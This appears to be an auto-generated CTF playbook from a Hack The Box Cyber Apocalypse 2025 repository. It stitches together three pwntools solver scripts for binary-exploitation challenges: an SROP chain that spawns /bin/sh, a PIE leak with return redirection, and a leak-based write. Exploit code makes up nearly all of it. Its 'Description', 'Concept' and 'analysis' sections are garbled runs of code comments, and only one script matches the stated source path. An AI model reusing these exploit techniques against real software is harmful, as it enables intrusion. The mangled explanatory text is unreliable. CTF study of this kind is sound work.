# solver

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-DF52F945FF4022D9`
> Repository: hackthebox/cyber-apocalypse-2025
> Original path: pwn/[Easy] Laconic/htb/solver.py
> Source: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/pwn/[Easy]%20Laconic/htb/solver.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `rop`
**Platform:** Cyber Apocalypse 2025
**Difficulty:** 

## Description

!/usr/bin/python3 Set LOCAL to True for local testing, False for remote Clear the screen for better output visibility Target binary for local testing Attempt counter Infinite loop to repeatedly attempt solving

## Concept

!/usr/bin/python3 Set LOCAL to True for local testing, False for remote Clear the screen for better output visibility Target binary for local testing Attempt counter Infinite loop to repeatedly attempt solving

## Objective

Use the documented solver script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- solver
- binary_exploitation
- Python

## Tools

python, pwntools, checksec

## Phases

### analysis: Review the documented script

!/usr/bin/python3 Search for "/bin/sh" in the binary and restrict to a range

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solver

Run the documented solver script with challenge-specific values.

```python
#!/usr/bin/python3
from pwn import *
import warnings
import os
warnings.filterwarnings('ignore')
context.arch = 'amd64'
context.log_level = 'critical'

fname = './laconic' 

LOCAL = False

os.system('clear')

if LOCAL:
  print('Running solver locally..\n')
  r    = process(fname)
else:
  IP   = str(sys.argv[1]) if len(sys.argv) >= 2 else '0.0.0.0'
  PORT = int(sys.argv[2]) if len(sys.argv) >= 3 else 1337
  r    = remote(IP, PORT)
  print(f'Running solver remotely at {IP} {PORT}\n')

e = ELF(fname, checksec=False)
rop = ROP(e)

# Search for "/bin/sh" in the binary and restrict to a range
binsh = 0x43238

print('[*] Gadgets: \n\t\t'
  f'pop rax: {rop.rax[0]:#04x}\n\t\t'
  f'syscall: {rop.syscall[0]:#04x}\n\t\t'
  f'/bin/sh: {binsh:#04x}\n'
  )

# Srop
frame     = SigreturnFrame()
frame.rax = 0x3b            # syscall number for execve
frame.rdi = binsh           # pointer to /bin/sh
frame.rsi = 0x0             # NULL
frame.rdx = 0x0             # NULL
frame.rip = rop.syscall[0]

pl  = b'w3th4nds'
pl += p64(rop.rax[0])
pl += p64(0xf)
pl += p64(rop.syscall[0])
pl += bytes(frame)

r.sendline(pl)

print('[*] Sedning SROP chain..\n')
pause(1)
print('[+] Done!\n')
r.sendline('cat flag*')
print(f'Flag -> {r.recvline_contains("HTB").decode()}\n')
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

!/usr/bin/python3 Set LOCAL to True for local testing, False for remote Clear the screen for better output visibility Target binary for local testing Attempt counter Infinite loop to repeatedly attempt solving

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solver

Run the documented solver script with challenge-specific values.

```python
#!/usr/bin/python3
from pwn import *
import warnings
import os
warnings.filterwarnings('ignore')
context.arch = 'amd64'
context.log_level = 'critical'

# Set LOCAL to True for local testing, False for remote
LOCAL = False #True

# Clear the screen for better output visibility
os.system('clear')

if LOCAL:
  print('Running solver locally..\n')
else:
  print(f'Running solver Remotely..\n')

# Target binary for local testing
fname = './contractor'

# Attempt counter
cnt = 1

# Infinite loop to repeatedly attempt solving
while True:
  if LOCAL:
    r = process(fname)
  else:
    IP = str(sys.argv[1]) if len(sys.argv) >= 2 else '0.0.0.0'
    PORT = int(sys.argv[2]) if len(sys.argv) >= 3 else 1337
    r = remote(IP, PORT)

  # Helper function to send input after a specific prompt
  sla = lambda x, y: r.sendlineafter(x, y)

  # Load the ELF binary for function and address resolution
  e = ELF(fname)

  try:
    # Step 1: Send initial inputs to set up the exploit
    sla('> ', 'w3t')
    sla('> ', 'h4nds')
    sla('> ', '69')
    pl = 'w3th4nds' * 2
    sla('> ', pl)

    # Step 2: Leak PIE base address from the response
    r.recvuntil(pl)
    pie_leak = r.recvline().strip()
    e.address = u64(pie_leak.ljust(8, b'\x00')) - 0x1b50
    print(f'\r[*] Tries: {cnt} -> PIE base: {e.address:#04x}', end='', flush=False)

    # Step 3: Craft the payload and trigger the vulnerability
    sla('> ', '4')
    payload  = b'\x00' * 0x20
    payload += b'\x3f'
    payload += p64(e.address + 0x101a)  # ret gadget
    payload += p64(e.sym.contract)
    sla(': ', payload)

    # Step 4: Confirm and attempt to extract the flag
    sla('> ', 'Yes')
    r.sendline('cat flag*')
    flag = r.recvline_contains('HTB', timeout=0.2)

    if b'HTB' in flag:
      print(f'\n\n[+] Flag -> {flag.decode()}\n')
      r.close()
      exit()
  except EOFError as e:
    # Handle EOF errors and increment the retry counter
    cnt += 1
    r.close()
```

**Expected:** The script produces the documented output or exploit result.

### analysis: Review the documented script

!/usr/bin/python3 Leak address Send leaked address + 1

**Expected:** The script's inputs and assumptions match the target.

### exploitation: solver

Run the documented solver script with challenge-specific values.

```python
#!/usr/bin/python3
from pwn import *
import warnings
import os
warnings.filterwarnings('ignore')
context.arch = 'amd64'
context.log_level = 'critical'

fname = './blessing' 

LOCAL = False

os.system('clear')

if LOCAL:
  print('Running solver locally..\n')
  r    = process(fname)
else:
  IP   = str(sys.argv[1]) if len(sys.argv) >= 2 else '0.0.0.0'
  PORT = int(sys.argv[2]) if len(sys.argv) >= 3 else 1337
  r    = remote(IP, PORT)
  print(f'Running solver remotely at {IP} {PORT}\n')

# Leak address
r.recvuntil('this: ')
leak = int(r.recv(14), 16)
print(f'Leaked address: {leak:#04x}')

# Send leaked address + 1
r.sendlineafter('length: ', str(leak + 1))
r.sendlineafter('song: ', 'pwned');

print(f'\nFlag --> {r.recvline_contains("HTB").decode()}\n')
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `hackthebox/cyber-apocalypse-2025`
- Path: `pwn/[Easy] Laconic/htb/solver.py`
- Commit: `843bdcc55112c5b68b05b5fe706fbbb1dad9b551`
- URL: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/pwn/[Easy]%20Laconic/htb/solver.py
- Source: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/pwn/[Medium]%20Contractor/htb/solver.py
- Source: https://github.com/hackthebox/cyber-apocalypse-2025/blob/843bdcc55112c5b68b05b5fe706fbbb1dad9b551/pwn/[Very%20Easy]%20Blessing/htb/solver.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
